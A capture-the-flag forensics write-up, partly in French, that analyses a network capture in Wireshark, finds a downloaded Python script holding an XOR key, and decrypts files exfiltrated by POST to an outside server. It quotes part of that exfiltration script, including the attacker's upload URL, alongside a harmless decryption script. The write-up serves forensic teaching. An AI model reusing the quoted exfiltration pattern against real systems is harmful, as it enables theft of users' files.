# [Baby web] - Write-up

---
**Catégorie :** Forensics
**Link :** https://github.com/UofTCTF/uoftctf-2026-chals-public/tree/main/baby-exfil

---

<br>

## Introduction
<pre style="white-space: pre-wrap;"><code>
Team K&K has identified suspicious network activity on their machine. Fearing that a competing team may be attempting to steal confidential data through underhanded means, they need your help analyzing the network logs to uncover the truth.
</code></pre>

<br>

## Overview
The goal of this forensics challenge was to analyse the network logs and discover which images have been uploaded.

<br>

## Analysis

The first step is to filter the noise. Since most data theft happens over the web, we start by filtering for HTTP traffic in Wireshark.

Filter: ```http```

Scanning through the logs, we see suspicious POST requests to a /upload endpoint. This indicates data is being sent out of the network.

Looking at the packet details, we see:
- Filename: **HNderw.png** (and others like **3G2BHzj.jpeg**)
- Content: It’s not an image; it’s a long string of Hexadecimal characters (e.g., **ce6009775e7b6f3b...**).

We can export these objects via ```Double-click on the package -> Find the image data in the MIME Multipart Media Encapsulation -> Copy as Printable text.``` to save them for later. However, the files are clearly encrypted or encoded, as they don't open as images. We need to find the encryption key.

We scroll through the packets or search for other file transfers.

At Frame 7560, we spot a very interesting GET request. The machine downloaded a Python script named ```JdRlPr1.py```.

**Request in Frame 7560**:
```HTTP
GET /JdRlPr1.py HTTP/1.1
Host: 35.238.80.16:8000
...
```

**The Response**:

We follow the HTTP Stream for this packet (```Right-click on the packet -> Follow -> HTTP Stream```), and we see the server responding with the actual source code!

```HTTP
HTTP/1.0 200 OK
...
import os
import requests

key = "G0G0Squ1d3Ncrypt10n"  # <--- WE FOUND THE KEY!
server = "http://34.134.77.90:8080/upload"

def xor_file(data, key):
    result = bytearray()
    for i in range(len(data)):
        result.append(data[i] ^ ord(key[i % len(key)]))
    return bytes(result)
...
```

Analysis:
- **Key Found**: G0G0Squ1d3Ncrypt10n
- **Algorithm Identified**: The script uses XOR encryption.
- **Process**: It reads a file,  XORs it with the key converts it to Hex and uploads it.

<br>

## Solution (Decryption)

Now that we have the Encrypted Payload (from the POST request) and the Key (from the GET request), we can reverse the process.

```Python
def decrypt_xor(hex_data, key):
    # 1. Convert hexadecimal to bytes
    encrypted_data = bytes.fromhex(hex_data)
    
    # 2. Apply the inverse XOR
    result = bytearray()
    for i in range(len(encrypted_data)):
        result.append(encrypted_data[i] ^ ord(key[i % len(key)]))
    return bytes(result)

# Open the file .pcapng.
# Find the packet POST /upload. (http.request.method == "POST")
# Double-click on the packet -> Finding image data at the MIME Multipart Media Encapsulation level -> Copy as Printable text. (or right-click on the packet -> Follow -> HTTP Stream)

# Data extracted from the POST request
hex_payload = "ce6009775e7b6f3b643..." # (Truncated for brevity)
key = "G0G0Squ1d3Ncrypt10n"

# Decryption
decrypted_content = decrypt_xor(hex_payload, key)

# Saving the File
with open("recovered_image.png", "wb") as f:
    f.write(decrypted_content)

print("Fichier récupéré : recovered_image.png")
```

Running the script recovers the original image. Opening **recovered_image.png** reveals the secret message. :tada:

:triangular_flag_on_post:
![baby_exfil_flag](./image/baby_exfil_flag.png)
:triangular_flag_on_post: